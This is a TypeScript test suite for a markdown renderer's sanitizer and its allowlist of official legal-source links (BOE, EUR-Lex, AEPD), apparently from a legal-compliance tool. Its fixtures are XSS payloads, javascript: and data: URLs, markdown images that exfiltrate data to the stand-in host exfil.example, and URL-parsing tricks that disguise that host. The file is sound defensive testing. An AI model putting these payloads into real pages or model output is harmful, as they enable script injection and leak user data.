import { destinoPermitido, renderMarkdown } from './markdown';

it('elimina scripts y mantiene el formato', () => {
  // CommonMark keeps the rest of a "<script" line as raw HTML, so the markdown goes on its own line.
  const html = renderMarkdown('<script>alert(1)</script>\n\n**hola**');
  expect(html).not.toContain('<script');
  expect(html).toContain('<strong>hola</strong>');
});

it('elimina manejadores de eventos', () => {
  expect(renderMarkdown('<img src=x onerror=alert(1)>')).not.toContain('onerror');
});

it('convierte las citas en blockquote', () => {
  expect(renderMarkdown('> "cita" — RGPD, p. 6')).toContain('<blockquote>');
});

// Second line behind the server's escaping (legaldev/docs/mcp/README.md, «Salida segura»).
describe('ganchos de DOMPurify', () => {
  const html = (md: string) => {
    const div = document.createElement('div');
    div.innerHTML = renderMarkdown(md);
    return div;
  };

  it('quita los atributos style', () => {
    const div = html('<span style="background:url(https://exfil.example/x)">texto</span>');
    expect(div.querySelector('[style]')).toBeNull();
    expect(div.textContent?.trim()).toBe('texto');
  });

  it('quita srcset, poster y background, que cargan algo solos', () => {
    const div = html(
      '<img src="/a.png" srcset="https://exfil.example/a.png 2x">\n\n<video poster="https://exfil.example/p.png"></video>\n\n<table background="https://exfil.example/b.png"><tr><td>x</td></tr></table>',
    );
    expect(div.querySelector('[srcset], [poster], [background]')).toBeNull();
    expect(div.innerHTML).not.toContain('exfil.example');
  });

  it('quita el destino de las imágenes y los enlaces que no van a una fuente oficial', () => {
    const div = html(
      '![x](https://exfil.example/?d=DATOS) [ver](https://exfil.example/?d=DATOS) [boe](https://www.boe.es@exfil.example/) <a href="javascript:alert(1)">js</a>',
    );
    expect(div.innerHTML).not.toContain('exfil.example');
    expect(div.querySelector('img')).not.toHaveAttribute('src');
    for (const a of div.querySelectorAll('a')) expect(a).not.toHaveAttribute('href');
  });

  it('conserva los enlaces a las fuentes oficiales, en otra pestaña y con noopener noreferrer', () => {
    const div = html('[BOE](https://www.boe.es/buscar/act.php?id=BOE-A-2018-16673) y [RGPD](https://eur-lex.europa.eu/eli/reg/2016/679/oj)');
    const links = div.querySelectorAll('a');
    expect(links).toHaveLength(2);
    for (const a of links) {
      expect(a.getAttribute('href')).toMatch(/^https:\/\/(www\.boe\.es|eur-lex\.europa\.eu)\//);
      expect(a).toHaveAttribute('rel', 'noopener noreferrer');
      expect(a).toHaveAttribute('target', '_blank');
    }
  });

  it('conserva los enlaces relativos, en la misma pestaña', () => {
    const a = html('[privacidad](#privacidad)').querySelector('a')!;
    expect(a).toHaveAttribute('href', '#privacidad');
    expect(a).toHaveAttribute('rel', 'noopener noreferrer');
    expect(a).not.toHaveAttribute('target');
  });

  it('una URL de la AEPD escrita en el texto sigue siendo enlace', () => {
    const a = html('Revisa https://www.aepd.es/guias/guia-cookies.pdf antes de diseñar el banner.').querySelector('a')!;
    expect(a).toHaveAttribute('href', 'https://www.aepd.es/guias/guia-cookies.pdf');
  });
});

// The cases of legaldev/tests/_casos_saneado.py (_DESTINOS_NO_OFICIALES) that,
// as an attribute value, take the browser to another host, and a few more.
describe('destinoPermitido juzga el destino como el oráculo del servidor', () => {
  it.each([
    'https://boe.es.exfil.example/',
    'https://boe.es@exfil.example/',
    'https://exfil.example/?u=https://www.boe.es',
    'https://exfil.example\\@boe.es',
    'https:\\\\exfil.example/',
    'javascript:alert(1)',
    'data:text/html;base64,PHNjcmlwdD4=',
    'ftp://www.boe.es/',
    'https://europa.eu/',
    'https://[::1',
    'https://www.boe.es\u00a0"@p.exfil.example/',
    '//exfil.example/x',
    'https://evilboe.es/',
    'mailto:a@exfil.example',
  ])('rechaza %s', (destino) => {
    expect(destinoPermitido(destino)).toBe(false);
  });

  it.each([
    'https://www.boe.es/buscar/act.php?id=BOE-A-2018-16673',
    'http://boe.es/x',
    'https://www.aepd.es/guias',
    'https://sedeaepd.gob.es/',
    'https://www.ccii.es/',
    'https://data.europa.eu/eli/reg/2016/679/oj',
    'https://EUR-LEX.europa.eu/x',
    '//www.boe.es/x',
    '#seccion',
    '/privacidad',
    'informe.md',
  ])('admite %s', (destino) => {
    expect(destinoPermitido(destino)).toBe(true);
  });
});
